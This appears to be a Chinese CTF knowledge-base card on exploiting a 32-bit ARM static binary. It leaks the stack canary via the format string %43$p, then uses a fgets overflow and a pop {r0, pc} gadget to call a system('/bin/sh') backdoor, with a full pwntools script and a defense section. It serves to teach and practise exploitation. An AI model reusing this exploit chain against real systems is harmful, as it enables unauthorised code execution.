---
id: binary-pwn-stack-arm32-fmt-canary-leak-pop-r0-ret2win-qemu
title: ARM32 静态程序栈 canary：`%N$p` 按栈偏移泄 canary 后 fgets 溢出，`pop {r0, pc}` 设参直接调用 system 后门
type: scenario
domain: binary
path: binary/pwn/stack
technique: arm32-format-string-canary-leak-pop-r0-ret2win
tags:
- pwn
- arm
- arm32
- canary
- format-string
- ret2win
- qemu
- stack-overflow
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1173
  verified_at: '2026-12-13T16:53:37+08:00'
  notes: 已对照原文全文及44图核对：ARM32静态程序canary位于R11+var_8、%43$p泄canary、fgets(v2,1000)溢出、pop {r0,pc}配/bin/sh指针调用system后门与exp一致；--force理由成立：与既有ARM32无canary ret2win卡相比触发条件与PoC明显不同；未填affected_versions
url: /docs/binary/pwn/stack/binary-pwn-stack-arm32-fmt-canary-leak-pop-r0-ret2win-qemu/
draft: false
kb_aliases:
- ARM 格式化字符串泄 canary
- ARM qemu-arm 调试
- pop {r0, pc}
- ARM canary 绕过
- ARM32 静态 ret2win
- shelltester-v2
---

## 一句话结论

ARM32 静态链接程序中，`vuln` 先 `printf(v1)` 格式化字符串、后 `fgets(v2, 1000)` 造成栈溢出，并带栈 canary 检查：先用 `%N$p`（原文 `%43$p`，N 按帧与调用约定校准）直接从栈上读出 canary，第二次输入用 `'a'*100 + canary + saved fp + pop {r0, pc} gadget + "/bin/sh" 指针 + 后门地址` 溢出；`pop {r0,pc}` 把 `/bin/sh` 字符串指针放进 R0 并跳转到后门 `gift()`（其内部 `system()` 以 R0 为参数）即可 getshell。

## 原理

- **ARM32 调用约定与栈**：参数寄存器 R0–R3，R7 存 syscall 号，R11 是帧指针（FP）、R13 是 SP、R15 是 PC；函数尾声常用 `POP {R11, PC}` 直接从栈恢复 FP 与返回地址。静态链接无 libc，但二进制内仍可复用其自身函数与字符串。
- **栈帧与 canary 位置**：`vuln` 序言 `PUSH {R11,LR}; ADD R11,SP,#4; SUB SP,#0xA0`，在 `R11+var_8`（FP 上方）保存 `__stack_chk_guard`；结尾从同一位置取值比较，不等则 `__stack_chk_fail`。canary 位于帧指针附近，格式化字符串的参数区覆盖整段栈帧，因此可按固定参数序号 `%N$p` 直接读出（原文 `%43$p`，N 取决于格式串缓冲位置、printf 实现与帧偏移，需 gdb 校准）。
- **两条读入路径**：`char v1[52]`（FP-0xA0）用 `fgets(v1, 50)` 读入并 `printf(v1)`（格式化字符串）；`char v2[100]`（FP-0x6C）用 `fgets(v2, 1000)` 读入（栈溢出，从 v2 起点到 canary 恰好 100 字节）。
- **设参与后门**：二进制内 `gift()` 为 `return system();`——即调用 system 时沿用当前 R0 作为命令指针。ROP 只需 `pop {r0, pc}` gadget：栈上依次放 `"/bin/sh"` 字符串地址（静态二进制内固定地址）与 `gift` 地址，`pop` 后 R0 指向 `/bin/sh`，PC 进入 `gift` 执行 `system(R0)`。
- **为什么不需要 libc**：静态 ARM 二进制自带 system 与 `/bin/sh` 字符串；canary 用 fmt 泄露；无需知道 libc 基址（也可以换 ret2syscall，但本题给了后门）。
- **动态调试**：`qemu-arm -g 2233 ./chall` 起 qemu 并监听 gdb 端口，`gdb-multiarch` 里 `target remote :2233`、`b *0x10608` 等断点；ARM 无 PIE 时地址固定，直接按反汇编偏移构造。

## 触发条件

- ARM32 静态 ELF（常配 `qemu-arm` 运行），开启栈 canary（`checksec` 显示 Canary found）。
- 存在"先 `printf(用户缓冲)` 再 `fgets(另一缓冲, 大长度)`"的函数，且 `fgets` 长度大于缓冲到 canary 的距离。
- canary 在格式化字符串参数区可命中（固定参数序号），或可用其它泄露原语。
- 二进制内有 `pop {r0, pc}` 一类同时设参+跳转的 gadget，以及以 R0 为参数的后门（如 `system()` 包装）与 `/bin/sh` 字符串。
- 无 PIE 或已泄露基址；有 PIE 时需先泄基址再算 gadget。

## 利用步骤

1. `qemu-arm -g 2233 ./chall` + `gdb-multiarch`：`target remote :2233`，在 vuln 入口/printf/fgets 处断点，确认帧布局与 canary 偏移。
2. 计算格式化字符串参数序号：从 `%1$p` 起逐个尝试或按 ARM 变参规则推算，找到输出 canary 的 `%N$p`（原文 `%43$p`）。
3. 计算第二段缓冲到 canary 的偏移（本例 100）、canary 后 saved fp（4 字节）、返回地址位置。
4. `ROPgadget --binary chall --only 'pop|ret'` 找 `pop {r0, pc}`（原文 0x6f25c）；确认 `/bin/sh` 字符串地址（原文 0x72688）与后门地址（原文 0x105B4）。
5. 发送 `b'a'*100 + p32(canary) + p32(fp) + p32(pop_r0_pc) + p32(bin_sh) + p32(gift)`；函数返回时 POP 恢复 PC 进入 `pop {r0,pc}`，再跳后门。
6. 交互验证 shell；若 canary 泄露格式不对，先确认 `%N$p` 槽位并注意 ARM 32 位地址按 8 位十六进制解析。

## PoC

原文 exp 核心（地址按目标二进制重算；未在本机复现）：

```python
from pwn import *

# qemu 起监听端口，gdb-multiarch 连 2233 调试
p = process(["qemu-arm", "-g", "2233", "../chall"])
p.recvuntil(b'Tell')

# 1) 格式化字符串泄 canary（原文 %43$p）
p.sendline(b'%43$p')
canary = int(p.recvuntil(b'\n')[:-1], 16)
log.success('canary ' + hex(canary))

# 2) fgets 溢出：100 字节到 canary，回填后 pop {r0,pc} 设参并跳后门
r0_pc   = 0x0006f25c      # pop {r0, pc}
bin_sh  = 0x00072688      # 二进制内 "/bin/sh" 字符串
gift    = 0x00105B4       # gift(): return system(); 以 R0 为命令参数
payload = b'a' * 100 + p32(canary) + p32(0) + p32(r0_pc) + p32(bin_sh) + p32(gift)
p.sendlineafter(b'before', payload)
p.interactive()
```

说明：`qemu-arm -g 端口` 会等待 gdb 连接，实际利用时去掉 `-g` 直接运行或远程连接；canary 低字节为 0x00，`%43$p` 输出的是完整 32 位值。

## 变体与关联

- 关联：[[binary-pwn-stack-arm32-ret2win-backdoor-qemu]]（ARM32 无 canary 的 ret2win：0x24 填充覆盖 LR 直跳后门）；本卡多一层 fmt 泄 canary，且用 `pop {r0,pc}` 给后门传 `/bin/sh` 参数。
- 关联：[[binary-pwn-format-string-canary-libc-leak-rop-system]]（x86-64 同思路：fmt 泄 canary/libc 再 ROP）。
- 变体：无 `pop {r0,pc}` 时用 `pop {r3,pc}` + `mov r0,r3` 等组合；有 libc 时可直接 ARM ret2libc（pop {r0,pc} 传参）；静态二进制也可 `ret2syscall`（R7=11 execve）。
- 边界：canary 参数序号随编译/优化变化；fgets 长度不足到 canary；有 PIE 时需先泄基址；qemu 用户态与真机 ABI 差异（如 EABI/OABI）需注意。

## 检测与防御

- 开发侧：`fgets` 长度严格等于缓冲区；`printf("%s", buf)` 而非 `printf(buf)`；开启 Canary 的同时也应对格式化字符串做防护（Canary 挡不住信息泄露）。
- 加固：PIE + ASLR 使 gadget/字符串地址不可预测；`-Wformat-security`、`_FORTIFY_SOURCE`。
- 检测：二进制中出现 `%43$p` 一类大序号位置参数与随后超长输入；qemu 进程被 gdb 远程 attach（2233 端口）在 CTF 之外也是可疑信号。
